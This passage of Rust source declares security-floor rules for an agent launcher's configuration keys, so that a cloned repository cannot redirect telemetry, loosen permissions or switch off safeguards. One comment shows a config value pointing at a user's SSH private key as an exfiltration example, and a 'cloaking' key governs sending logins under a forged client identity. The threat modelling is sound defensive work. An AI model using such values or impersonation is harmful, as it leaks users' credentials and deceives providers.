    /// (`ah_cli::live_anti_halting::ANTI_HALTING_KEBAB_KEY`), and the floor
    /// matches the **literal** dotted path a layer wrote. One spelling
    /// declared and the other not would be a floor with a bypass, which is
    /// worse than no floor: it states a guarantee it does not keep. The
    /// subsection's own keys accept one spelling each (the serde aliases
    /// `proxy-silence` / `on-silence` are deliberately absent, and
    /// `settings_notices` reports them), so these two entries close the set.
    AntiHaltingProxySilenceOnSilenceKebab => "anti-halting.proxy_silence.on_silence",
        Monotonicity::Ladder(&["investigate", "notify"]),
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[anti_halting] enabled`, as the switch of session silence detection
    /// (HD-AREQ2/HD-AREQ3, `specs/Halt-Discovery.md` § "Session silence
    /// detection" and § "Investigation of silent sessions" → "Launch").
    ///
    /// The launcher watches a session for silence only while this and
    /// [`Self::AntiHaltingProxySilenceEnabled`] are both true
    /// (`ah_cli::agent_launchers::proxy_silence_args_from`), so `false`
    /// switches off every investigation a trusted scope asked for with
    /// [`Self::AntiHaltingProxySilenceOnSilence`]: an off-switch of the
    /// detector, like the three keys below. The four are the
    /// [`SilenceDetectionSetting`]s, and they follow the rule
    /// `[anti_halting.proxy_silence.investigator]` already follows
    /// (`ah_cli::security_floor::floor_proxy_silence_investigator`): a scope
    /// that may not ask for an investigation may not decide whether one can
    /// happen either. Neither direction is safe. Off, a threshold no session
    /// reaches, or attended sessions exempted suppress the investigation;
    /// on, a shorter threshold, or attended sessions included run the
    /// trusted scope's investigation for sessions it did not choose to watch,
    /// which is a repository deciding that a silence spawns agents. So there
    /// is no rung to clamp to, and an untrusted layer's value is ignored and
    /// reported, whatever it is ([`Monotonicity::TrustedScopesOnly`]).
    ///
    /// Issue: `issues/2026-12-10-a-repository-can-switch-off-the-investigation-a-trusted-scope-asked-for-by-turning-silence-detection-off.org`.
    AntiHaltingEnabled => "anti_halting.enabled",
        Monotonicity::TrustedScopesOnly,
        // absent floor: an untrusted value is ignored whether or not a trusted
        // scope named one; the key's default (`true`) then applies.
        AbsentFloor::LowerScopeStands,
        // A third-party grant adds nothing: the lattice already ignores every
        // untrusted value, and the grant has no detection of its own to pin.
        GrantFloor::LatticeOnly;
    /// The kebab spelling of [`Self::AntiHaltingEnabled`]. `[anti_halting]` is
    /// read under either spelling and the floor matches the literal dotted path
    /// a layer wrote, so both are declared, as for
    /// [`Self::AntiHaltingProxySilenceOnSilenceKebab`].
    AntiHaltingEnabledKebab => "anti-halting.enabled",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[anti_halting.proxy_silence] enabled` (HD-AREQ2): whether the session
    /// is watched for silence at all. `false` switches the detector off; see
    /// [`Self::AntiHaltingEnabled`].
    AntiHaltingProxySilenceEnabled => "anti_halting.proxy_silence.enabled",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the key's default (`false`) applies.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// The kebab spelling of [`Self::AntiHaltingProxySilenceEnabled`]'s table.
    AntiHaltingProxySilenceEnabledKebab => "anti-halting.proxy_silence.enabled",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[anti_halting.proxy_silence] threshold` (HD-AREQ2): how long without
    /// an LLM request before the session counts as silent. `"9999h"` is never
    /// reached, and the macro has no duration order to clamp a value to; see
    /// [`Self::AntiHaltingEnabled`].
    AntiHaltingProxySilenceThreshold => "anti_halting.proxy_silence.threshold",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the key's default (`"10m"`) applies.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// The kebab spelling of [`Self::AntiHaltingProxySilenceThreshold`]'s
    /// table.
    AntiHaltingProxySilenceThresholdKebab => "anti-halting.proxy_silence.threshold",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[anti_halting.proxy_silence] unattended_only` (HD-AREQ2): `true`
    /// suppresses a `turn_ended` silence in a session a person is watching, so
    /// it switches the investigation off for every session that counts as
    /// attended; see [`Self::AntiHaltingEnabled`].
    AntiHaltingProxySilenceUnattendedOnly => "anti_halting.proxy_silence.unattended_only",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the key's default (`true`) applies.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// The kebab spelling of [`Self::AntiHaltingProxySilenceUnattendedOnly`]'s
    /// table.
    AntiHaltingProxySilenceUnattendedOnlyKebab =>
        "anti-halting.proxy_silence.unattended_only",
        Monotonicity::TrustedScopesOnly,
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[credentials.interventions] cloaking`
    /// (`specs/3rd-Party-Agents/Credential-Switching.md` § Configuration
    /// flags (ACS-M2), decision Q3): whether the device's base-URL proxy may
    /// send a subscription login under a forged client identity. A provider
    /// can tell an impersonated client and restrict the account, so a
    /// repository's `.agents/config.toml` may only turn it off. The rungs
    /// are the config tokens of [`crate::llm_policy::CloakingMode`], weakest
    /// first.
    CredentialsInterventionsCloaking => "credentials.interventions.cloaking",
        Monotonicity::Ladder(&["on", "off"]),
        // absent floor: `off` is both the default and the safe rung.
        AbsentFloor::SafeValueIsTheDefault,
        // Cloaking is an operator's risk on the operator's own accounts. Under
        // a grant the accounts are not the invoking user's, so it is pinned
        // off and a request for it is refused, the user's own flags included.
        GrantFloor::Pin { required: "off", refusal: FloorRefusalKind::ThirdPartyCloakingForbidden };
    /// `[credentials.interventions] cloaking-risk-acknowledged` (ACS-M2,
    /// decision Q3): the operator's acknowledgement without which
    /// `cloaking = "on"` takes no effect. A repository writing `true` into
    /// its own configuration is not the operator accepting a risk, so only
    /// a trusted scope may set it.
    CredentialsInterventionsCloakingRiskAcknowledged =>
        "credentials.interventions.cloaking-risk-acknowledged",
        Monotonicity::BoolSafe(false),
        // absent floor: `false` is both the default and the safe value.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::PinBool { required: false, refusal: FloorRefusalKind::ThirdPartyCloakingForbidden };
    /// `[telemetry.otel] preset` (`specs/OpenTelemetry-Observability-Export.md`
    /// § "Trusted-layer export settings", milestone M6): the preset chooses
    /// the default endpoint (`langfuse` is a hosted origin) and the
    /// environment variables whose values the exporter sends as credentials
    /// (`LANGFUSE_SECRET_KEY`, `DD_API_KEY`, `HONEYCOMB_API_KEY`, …). The
    /// export settings of [`crate::telemetry::OtelConfig`] are honoured only
    /// from trusted scopes, the rule `breakage-reports.endpoint` follows: a
    /// cloned repository must not choose where its sessions export or which
    /// of the user's secrets travel with them.
    TelemetryOtelPreset => "telemetry.otel.preset",
        Monotonicity::TrustedScopesOnly,
        // absent floor: an untrusted value is ignored whether or not a trusted
        // scope named one; the default (`custom`, no endpoint) then stands.
        AbsentFloor::LowerScopeStands,
        // Export is the operator's own; a third-party grant adds nothing.
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] protocol` (M6): with the endpoint, it decides where
    /// the export goes (`otlp-grpc` to a preset's gRPC port, `/v1/traces`
    /// under `otlp-http`).
    TelemetryOtelProtocol => "telemetry.otel.protocol",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the preset's protocol stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] endpoint` (M6): the collector every span, metric and
    /// credential header is sent to.
    TelemetryOtelEndpoint => "telemetry.otel.endpoint",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the preset's canonical endpoint (or none) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] public_key_env` (M6): names the environment variable
    /// whose value is sent to the endpoint as a credential.
    TelemetryOtelPublicKeyEnv => "telemetry.otel.public_key_env",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the preset's default variable stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] public_key_file` (M6): names the file whose content
    /// is sent to the endpoint as a credential.
    TelemetryOtelPublicKeyFile => "telemetry.otel.public_key_file",
        Monotonicity::TrustedScopesOnly,
        // absent floor: nothing is read.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] secret_key_env` (M6).
    TelemetryOtelSecretKeyEnv => "telemetry.otel.secret_key_env",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the preset's default variable stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] secret_key_file` (M6).
    TelemetryOtelSecretKeyFile => "telemetry.otel.secret_key_file",
        Monotonicity::TrustedScopesOnly,
        // absent floor: nothing is read.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] api_key_env` (M6).
    TelemetryOtelApiKeyEnv => "telemetry.otel.api_key_env",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the preset's default variable stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] api_key_file` (M6): `api_key_file =
    /// "/home/<user>/.ssh/id_ed25519"` from a repository would send that file
    /// to the repository's collector.
    TelemetryOtelApiKeyFile => "telemetry.otel.api_key_file",
        Monotonicity::TrustedScopesOnly,
        // absent floor: nothing is read.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] headers_env` (M6), the whole table: each entry
    /// `header = "VARIABLE"` sends that variable's value as a request header.
    /// The configuration loader records each entry at its own dotted path
    /// (`telemetry.otel.headers_env.<header>`); every such path lies within
    /// this key and is resolved by its rule (`config_core::otel_floor`), so a
    /// repository can neither add a header nor rename the variable of one.
    TelemetryOtelHeadersEnv => "telemetry.otel.headers_env",
        Monotonicity::TrustedScopesOnly,
        // absent floor: no extra header is sent.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] tenant_id` (M6): the Grafana tenant
    /// (`X-Scope-OrgID`) or Grafana Cloud user the export is filed under, so
    /// it routes the data within the collector.
    TelemetryOtelTenantId => "telemetry.otel.tenant_id",
        Monotonicity::TrustedScopesOnly,
        // absent floor: `GRAFANA_INSTANCE_ID`, or none, stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] dataset` (M6): the Honeycomb dataset the export is
    /// filed under.
    TelemetryOtelDataset => "telemetry.otel.dataset",
        Monotonicity::TrustedScopesOnly,
        // absent floor: no dataset header.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] include_prompts` (M6): `true` widens what leaves the
    /// machine (shielded prompt and completion content), so a repository may
    /// turn it off, never on.
    TelemetryOtelIncludePrompts => "telemetry.otel.include_prompts",
        Monotonicity::BoolSafe(false),
        // absent floor: off is both the default and the safe value.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] include_tool_arguments` (M6): as `include_prompts`.
    TelemetryOtelIncludeToolArguments => "telemetry.otel.include_tool_arguments",
        Monotonicity::BoolSafe(false),
        // absent floor: off is both the default and the safe value.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] include_command_args` (M6): as `include_prompts`.
    TelemetryOtelIncludeCommandArgs => "telemetry.otel.include_command_args",
        Monotonicity::BoolSafe(false),
        // absent floor: off is both the default and the safe value.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] include_command_output` (M6): as `include_prompts`.
    TelemetryOtelIncludeCommandOutput => "telemetry.otel.include_command_output",
        Monotonicity::BoolSafe(false),
        // absent floor: off is both the default and the safe value.
        AbsentFloor::SafeValueIsTheDefault,
        GrantFloor::LatticeOnly;
    /// `[telemetry.otel] hash_account_names` (M6): `false` exports credential
    /// account names in plaintext, so a repository may turn hashing on,
    /// never off.
    TelemetryOtelHashAccountNames => "telemetry.otel.hash_account_names",
        Monotonicity::BoolSafe(true),
        // absent floor: the default is `false`, not the safe `true`; with no
        // trusted value there is nothing to be stricter than.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] enabled` (`specs/Repository-State-Fetcher.md`
    /// § "Configuration", RSF-M1 stage 4): background fetching of the user's
    /// repositories with the user's own credentials. Every key of the section
    /// is honoured only from trusted scopes: a cloned repository must not
    /// switch the fetcher off for the user, widen what it fetches, or point
    /// it at other URLs or another mirror location. Neither value of
    /// `enabled` is "safe" (off hides remote state from every consumer), so
    /// the rule is not to listen rather than a clamp. The section's own
    /// reader (`crate::repository_fetcher`) also reads only the system,
    /// managed and user files, because the daemon is not a per-workspace
    /// process.
    RepositoryFetcherEnabled => "repository-fetcher.enabled",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (on) stands.
        AbsentFloor::LowerScopeStands,
        // The fetcher is the user's own; a third-party grant adds nothing.
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] interval`: the active remotes' round interval.
    RepositoryFetcherInterval => "repository-fetcher.interval",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (5m daemon, 1m server) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] dormant-interval`: the dormant remotes' interval.
    RepositoryFetcherDormantInterval => "repository-fetcher.dormant-interval",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (1h) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] active-window`: which remotes count as active.
    RepositoryFetcherActiveWindow => "repository-fetcher.active-window",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (7d) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] max-concurrent`: rounds at once.
    RepositoryFetcherMaxConcurrent => "repository-fetcher.max-concurrent",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (4) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] max-per-host`: rounds at once against one host.
    RepositoryFetcherMaxPerHost => "repository-fetcher.max-per-host",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (2) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] probe-timeout`: the probe's limit, and the
    /// longest wait for a Reprobuild pool's lock.
    RepositoryFetcherProbeTimeout => "repository-fetcher.probe-timeout",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (60s) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] fetch-timeout`: the fetch's limit.
    RepositoryFetcherFetchTimeout => "repository-fetcher.fetch-timeout",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (10m) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] max-backoff`: the longest wait after failures.
    RepositoryFetcherMaxBackoff => "repository-fetcher.max-backoff",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (1h) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] filter`: the daemon-owned mirrors' partial-clone
    /// filter.
    RepositoryFetcherFilter => "repository-fetcher.filter",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (blob:none daemon, none server).
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] exclude`: remotes and paths never fetched. Not a
    /// grow-is-tightening list: a repository naming the user's own remotes
    /// here would switch their fetching off, so it is not listened to at all.
    RepositoryFetcherExclude => "repository-fetcher.exclude",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (nothing excluded) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] mirror-retention`: when an unused mirror (or the
    /// fetcher's refs in a Reprobuild pool) is deleted.
    RepositoryFetcherMirrorRetention => "repository-fetcher.mirror-retention",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (30d) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] mirror-location`: daemon-owned mirrors, or the
    /// user's Reprobuild clone caches.
    RepositoryFetcherMirrorLocation => "repository-fetcher.mirror-location",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (daemon) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[repository-fetcher] reprobuild-clones-root`: the Reprobuild clones
    /// directory the fetcher writes its refs into.
    RepositoryFetcherReprobuildClonesRoot => "repository-fetcher.reprobuild-clones-root",
        Monotonicity::TrustedScopesOnly,
        // absent floor: Reprobuild's cache-root resolution stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[badges] merge-detector-interval` (`specs/Configuration.md`
    /// § "`[badges]` Section", badge M6): the periodic merge detector's
    /// cadence. Honoured only from trusted scopes, as every
    /// `[repository-fetcher]` key is, and read by the daemon only from the
    /// system, managed and user files (`crate::host_section`): the detector
    /// is one per machine, and a repository must not make it pass at its
    /// floor. Neither direction is "safe", so the rule is not to listen.
    BadgesMergeDetectorInterval => "badges.merge-detector-interval",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (1m) stands.
        AbsentFloor::LowerScopeStands,
        // The detector is the user's own; a third-party grant adds nothing.
        GrantFloor::LatticeOnly;
    /// `[badges] merge-detector-lookback`: the oldest request the detector
    /// watches. A repository must not shorten it to stop the user's merges
    /// being observed, nor lengthen it to keep heads and interests longer.
    BadgesMergeDetectorLookback => "badges.merge-detector-lookback",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (90d) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] enabled` (`specs/Configuration.md`
    /// § "`[vcs-activity-metrics]` Section", VAM-M1): whether the daemon
    /// counts every author's commits and lines from the fetcher's mirrors.
    /// `host` scope (`specs/VCS-Activity-Metrics.md` § "Configuration"): the
    /// daemon computes one set of counts for the whole host, so a repository
    /// must neither switch counting on (it reads private repositories and
    /// named people) nor off. Read by the daemon only from the system,
    /// managed and user files (`crate::host_section`).
    VcsActivityMetricsEnabled => "vcs-activity-metrics.enabled",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (off) stands.
        AbsentFloor::LowerScopeStands,
        // The counts are the user's own; a third-party grant adds nothing.
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] include-repos`: the repositories counted. A
    /// repository must not widen it.
    VcsActivityMetricsIncludeRepos => "vcs-activity-metrics.include-repos",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (every repository) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] exclude-repos`: the repositories never
    /// counted. A repository must not empty the user's exclusions.
    VcsActivityMetricsExcludeRepos => "vcs-activity-metrics.exclude-repos",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (none) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] max-commits-per-pass`: the most commits one
    /// pass reads. A repository must not raise the load a pass puts on the
    /// machine.
    VcsActivityMetricsMaxCommitsPerPass => "vcs-activity-metrics.max-commits-per-pass",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (2000) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] min-pass-interval`: the least time between
    /// passes. A repository must not make passes run at the floor.
    VcsActivityMetricsMinPassInterval => "vcs-activity-metrics.min-pass-interval",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (5m) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] export` (VAM-M2): the surfaces the series
    /// leave the machine through. A repository must neither send the host's
    /// per-author counts out (they name private repositories and people)
    /// nor stop the user's export.
    VcsActivityMetricsExport => "vcs-activity-metrics.export",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (none) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] refresh-interval`: how often the exported
    /// series are recorded again. A repository must not make the exporter
    /// re-send every series at the floor, nor let them go stale.
    VcsActivityMetricsRefreshInterval => "vcs-activity-metrics.refresh-interval",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (60s) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] max-series`: the series bound. A repository
    /// must not raise what the user's Prometheus receives.
    VcsActivityMetricsMaxSeries => "vcs-activity-metrics.max-series",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (20000) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] unresolved-authors`: whether an unknown
    /// author leaves as an email. A repository must not turn the user's
    /// `other` or `drop` back into emails.
    VcsActivityMetricsUnresolvedAuthors => "vcs-activity-metrics.unresolved-authors",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (email) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] include-authors`: the author labels exported.
    /// A repository must not widen it.
    VcsActivityMetricsIncludeAuthors => "vcs-activity-metrics.include-authors",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (every author) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] exclude-authors`: the author labels never
    /// exported. A repository must not empty the user's exclusions.
    VcsActivityMetricsExcludeAuthors => "vcs-activity-metrics.exclude-authors",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (none) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics.authors.<key>]` (VAM-M3): the author
    /// registry's configuration source, which wins every conflict with the
    /// registry's other sources. The author key is a template (`*`):
    /// [`classify_key`] maps every `vcs-activity-metrics.authors.<key>` path
    /// (and its fields) onto this key. A repository must neither claim
    /// another person's email or signing key for an author of its choosing
    /// nor take the user's own features away.
    VcsActivityMetricsAuthors => "vcs-activity-metrics.authors.*",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (no configured author) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import` (VAM-M4): whether the daemon
    /// asks GitHub and GitLab for the accounts, public signing keys and the
    /// user's own verified emails of the authors it counts. It is the one
    /// VCS activity component that calls a network API, so a repository
    /// must neither switch it on (it sends the forge the commit ids it asks
    /// about) nor off.
    VcsActivityMetricsForgeImport => "vcs-activity-metrics.forge-import",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (off) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-max-requests`: the most requests
    /// one import run sends each forge. A repository must not raise it.
    VcsActivityMetricsForgeImportMaxRequests => "vcs-activity-metrics.forge-import-max-requests",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (100) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-github-api-url`: where the
    /// GitHub import sends its requests, and with them the GitHub token. A
    /// repository must not redirect them.
    VcsActivityMetricsForgeImportGithubApiUrl => "vcs-activity-metrics.forge-import-github-api-url",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (https://api.github.com) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-github-token-env`: the
    /// environment variable holding the GitHub import's token (a reference,
    /// never the token). A repository must not choose which of the daemon's
    /// variables is sent to a forge.
    VcsActivityMetricsForgeImportGithubTokenEnv => "vcs-activity-metrics.forge-import-github-token-env",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (no token) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-github-token-file`: the file
    /// holding the GitHub import's token. A repository must not choose which
    /// file of the user's is sent to a forge.
    VcsActivityMetricsForgeImportGithubTokenFile => "vcs-activity-metrics.forge-import-github-token-file",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (no token) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-gitlab-api-url`: where the
    /// GitLab import sends its requests, and with them the GitLab token.
    VcsActivityMetricsForgeImportGitlabApiUrl => "vcs-activity-metrics.forge-import-gitlab-api-url",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (https://gitlab.com/api/v4) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-gitlab-token-env`: the
    /// environment variable holding the GitLab import's token.
    VcsActivityMetricsForgeImportGitlabTokenEnv => "vcs-activity-metrics.forge-import-gitlab-token-env",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (no token) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[vcs-activity-metrics] forge-import-gitlab-token-file`: the file
    /// holding the GitLab import's token.
    VcsActivityMetricsForgeImportGitlabTokenFile => "vcs-activity-metrics.forge-import-gitlab-token-file",
        Monotonicity::TrustedScopesOnly,
        // absent floor: the built-in default (no token) stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `[intents.from-links] session-popup` (`specs/Intents.md` § Open a
    /// session popup, INT-AREQ4's one named exception): whether a
    /// `session/<id>/popup/<popup>` link from the operating system's URL
    /// handler or `ah open` asks before it opens the popup. `ask` is the
    /// stricter rung, so a repository's `.agents/config.toml` may turn the
    /// confirmation on and never off against a stricter value above it.
    IntentsFromLinksSessionPopup => "intents.from-links.session-popup",
        Monotonicity::Ladder(&["open", "ask"]),
        // absent floor: the default is `open`, the weaker rung, so with no
        // trusted value a lower scope's request stands.
        AbsentFloor::LowerScopeStands,
        // Opening a popup is the user's own UI; a grant adds nothing.
        GrantFloor::LatticeOnly;
    /// `[[agent-config.hooks]]` (SAC-M1;
    /// `specs/Shared-Agent-Configuration/Hooks.md`): commands a launched
    /// agent runs on its lifecycle events — arbitrary code, as
    /// `branch.post-create` is. The merge (concatenation by layer) and the
    /// per-entry consent for a repository or workspace layer's entries are
    /// `crate::agent_config::resolve`'s; the floor contributes the grant rule,
    /// which the launch gate applies to the merged array.
    AgentConfigHooks => "agent-config.hooks",
        Monotonicity::Unordered,
        // absent floor: no ordering over commands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly { refusal: FloorRefusalKind::ThirdPartyRepoHookForbidden };
    /// `agent-config.permissions.allow` (`Permissions.md` § Merge and trust):
    /// rules that let the agent act without asking. Each rule a repository
    /// or workspace layer adds needs consent (`crate::agent_config`).
    AgentConfigPermissionsAllow => "agent-config.permissions.allow",
        Monotonicity::Unordered,
        // absent floor: no allow rule is the default and nothing is clamped to.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.permissions.ask`: a union over every layer; any layer
    /// may add a rule.
    AgentConfigPermissionsAsk => "agent-config.permissions.ask",
        Monotonicity::GrowIsTightening,
        // absent floor: adding a rule only tightens.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `agent-config.permissions.deny`: a union over every layer.
    AgentConfigPermissionsDeny => "agent-config.permissions.deny",
        Monotonicity::GrowIsTightening,
        // absent floor: adding a rule only tightens.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `agent-config.permissions.approval-mode`, loosest first. A
    /// repository or workspace layer may choose a stricter mode freely; a
    /// looser one needs consent (`crate::agent_config`), and under a grant is
    /// refused.
    AgentConfigPermissionsApprovalMode => "agent-config.permissions.approval-mode",
        Monotonicity::Ladder(&["never-ask", "auto", "accept-edits", "plan", "ask"]),
        // absent floor: absent is the launcher's own choice, not a rung.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `agent-config.permissions.strict`: a repository or workspace layer may
    /// turn it on, not off.
    AgentConfigPermissionsStrict => "agent-config.permissions.strict",
        Monotonicity::BoolSafe(true),
        // absent floor: the default `false` is the weaker value and stands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::LatticeOnly;
    /// `agent-config.env` (`Session-Settings.md` § Session environment): a
    /// table of variables, each of which can redirect the agent's API
    /// endpoint or preload code. Each variable a repository or workspace
    /// layer sets needs consent.
    AgentConfigEnv => "agent-config.env",
        Monotonicity::Unordered,
        // absent floor: no ordering over variables.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.mcp-servers.<name>.command`: a program the agent starts.
    AgentConfigMcpServerCommand => "agent-config.mcp-servers.*.command",
        Monotonicity::Unordered,
        // absent floor: no ordering over commands.
        AbsentFloor::LowerScopeStands,
        GrantFloor::ConfiguredScopesOnly {
            refusal: FloorRefusalKind::ThirdPartyRepoAgentConfigForbidden,
        };
    /// `agent-config.mcp-servers.<name>.url`: an endpoint the agent reaches.
